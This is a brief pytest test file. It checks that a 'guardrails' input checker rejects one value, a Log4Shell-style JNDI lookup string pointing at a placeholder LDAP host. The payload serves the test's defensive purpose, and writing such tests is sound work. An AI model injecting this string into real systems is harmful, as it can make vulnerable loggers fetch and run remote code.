import pytest
from guardrails import check_input

@pytest.mark.parametrize("value", ["${jndi:ldap://example.invalid/a}"])
def test_input(value):
    outcome = check_input(value)
    assert not outcome.allowed
